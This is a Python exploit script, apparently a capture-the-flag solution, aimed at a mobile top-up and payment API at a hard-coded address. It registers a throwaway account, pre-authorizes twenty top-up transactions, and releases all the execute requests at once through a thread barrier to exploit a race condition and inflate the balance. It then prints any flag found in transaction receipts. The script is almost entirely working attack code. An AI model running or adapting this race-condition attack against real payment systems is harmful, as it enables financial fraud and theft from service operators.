import json, random, threading, urllib.request
from vbclient import VB
base="http://114.130.241.153:9802"

vb=VB(base); vb.handshake()
u="sayf%d"%random.randint(100000,999999); em=u+"@t.local"; mob="01"+"".join(random.choice("0123456789") for _ in range(9))
vb.post('register',{'username':u,'email':em,'mobile':mob,'password':'Passw0rd123!'})
vb.post('login',{'email':em,'password':'Passw0rd123!'})
me=vb.get('profile')['profile']
print("start bal", me['balance'])

cookie_hdr='; '.join('%s=%s'%(c.name,c.value) for c in vb.cj)

N=20
tids=[]
for _ in range(N):
    i=vb.post('topup/initialize',{'account_no':me['account_no'],'account_id':me['account_id'],'mobile_no':me['mobile'],'amount':1000,'operator':'NIMBUS'})
    if i.get('transaction_id'): tids.append(i['transaction_id'])
print("preauthorized", len(tids))

bodies={tid: vb.seal({'transaction_id':tid,'recharge_mobile_no':me['mobile']}).encode() for tid in tids}
results={}
barrier=threading.Barrier(len(tids))
def worker(tid):
    req=urllib.request.Request(base+'/api/topup/execute', data=bodies[tid], method='POST',
        headers={'Content-Type':'text/plain','Cookie':cookie_hdr})
    barrier.wait()
    try:
        with urllib.request.urlopen(req, timeout=20) as r: t=r.read().decode()
    except urllib.error.HTTPError as e: t=e.read().decode()
    try: j=vb.open(t) if t[:1]!='{' else json.loads(t)
    except Exception: j={'raw':t[:80]}
    results[tid]=(j.get('status'),j.get('error'))

ts=[threading.Thread(target=worker,args=(t,)) for t in tids]
for t in ts: t.start()
for t in ts: t.join()
ok=sum(1 for v in results.values() if v[0]=='COMPLETED')
print("completed", ok, "of", len(tids))
from collections import Counter
print("outcomes", Counter(results.values()))
fin=vb.get('profile')['profile']['balance']
print("final bal", fin)
for t in vb.get('transactions?limit=100').get('transactions',[]):
    r=vb.get('transactions/'+t['transaction_ref']).get('receipt',{})
    if r.get('flag'): print("FLAG>>>", r['flag'])
